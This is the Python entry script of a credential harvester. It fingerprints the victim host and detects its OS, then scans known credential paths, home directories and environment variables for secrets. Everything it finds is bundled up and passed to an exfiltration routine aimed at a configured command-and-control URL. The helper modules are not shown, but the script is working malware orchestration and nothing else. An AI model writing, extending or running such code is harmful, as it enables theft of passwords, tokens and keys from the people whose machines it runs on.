#!/usr/bin/env python3
# harvester.py - Main entry point for credential harvester
import sys
import os
from utils import setup_logging, get_target_info
from config import (
    OS_TYPE, KNOWN_PATHS, RECURSIVE_SEARCH_PATHS, MAX_RECURSION_DEPTH,
    ALLOWED_EXTENSIONS, AES_KEY, C2_URL, AUTH_TOKEN
)
from scanner import scan_known_paths, list_files_recursive
from extractor import extract_from_file, extract_from_environment_linux, extract_from_environment_windows
from exfil import exfiltrate

def main():
    logger = setup_logging()
    logger.info("Starting credential harvester")
    
    # 1. Target identification
    target_info = get_target_info()
    logger.info(f"Target: {target_info['hostname']} ({target_info['ip_address']}) - User: {target_info['username']}")
    
    # 2. OS detection already done in config (OS_TYPE)
    logger.info(f"Detected OS: {OS_TYPE}")
    
    # 3. Collect secrets
    all_secrets = {}
    
    # 3a. Known paths
    known_paths_list = KNOWN_PATHS.get(OS_TYPE, [])
    if known_paths_list:
        logger.info(f"Scanning {len(known_paths_list)} known paths")
        files = scan_known_paths(known_paths_list)
        for filepath in files:
            logger.debug(f"Checking known file: {filepath}")
            secrets = extract_from_file(filepath)
            if secrets:
                all_secrets[filepath] = secrets
                logger.info(f"Found secrets in {filepath}")
    
    # 3b. Recursive scan (home directory up to MAX_RECURSION_DEPTH)
    recursive_roots = RECURSIVE_SEARCH_PATHS.get(OS_TYPE, [])
    if recursive_roots:
        logger.info(f"Recursively scanning {recursive_roots} (depth {MAX_RECURSION_DEPTH})")
        for root in recursive_roots:
            for filepath in list_files_recursive(root, MAX_RECURSION_DEPTH, ALLOWED_EXTENSIONS):
                # Avoid re-scanning files already processed in known paths
                if filepath in all_secrets:
                    continue
                secrets = extract_from_file(filepath)
                if secrets:
                    all_secrets[filepath] = secrets
                    logger.info(f"Found secrets in {filepath}")
    
    # 3c. Environment variables
    logger.info("Extracting environment variables")
    if OS_TYPE == "Linux":
        env_secrets = extract_from_environment_linux()
    else:
        env_secrets = extract_from_environment_windows()
    if env_secrets:
        all_secrets["ENVIRONMENT_VARIABLES"] = env_secrets
        logger.info(f"Found {len(env_secrets)} secrets in environment")
    
    # 4. Prepare final payload
    payload = {
        "target": target_info,
        "secrets": all_secrets
    }
    
    # 5. Exfiltrate
    if exfiltrate(payload, logger):
        logger.info("Done - secrets delivered")
    else:
        logger.error("Exfiltration failed - secrets not sent")
    
    # 6. Clean exit
    sys.exit(0)

if __name__ == "__main__":
    main()